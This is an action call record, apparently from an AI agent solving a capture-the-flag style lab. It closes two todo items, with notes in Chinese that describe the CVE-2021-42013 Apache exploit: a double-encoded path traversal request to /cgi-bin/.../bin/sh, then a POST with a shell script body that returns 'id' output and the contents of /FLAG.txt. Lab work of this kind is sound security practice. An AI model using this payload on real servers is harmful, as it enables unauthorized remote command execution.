# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"close":[{"id":"cve-42013-traversal","outcome":"resolved","reason":"CVE-2021-42013 穿越已验证：GET /cgi-bin/.%%32e/.%%32e/.%%32e/.%%32e/bin/sh 返回 500，证明穿越越过 cgi-bin 映射（见 evidence apache42013-rce-flag）","refs":["apache42013-rce-flag"]},{"id":"cve-42013-rce","outcome":"resolved","reason":"POST 同路径带 shell 脚本体返回 200，执行 id 输出 uid=1(daemon)，cat /FLAG.txt 得 flag{34bf3705-7f13-4540-b94f-273371c323f1}","refs":["apache42013-rce-flag"]}],"current":"report"}}
```

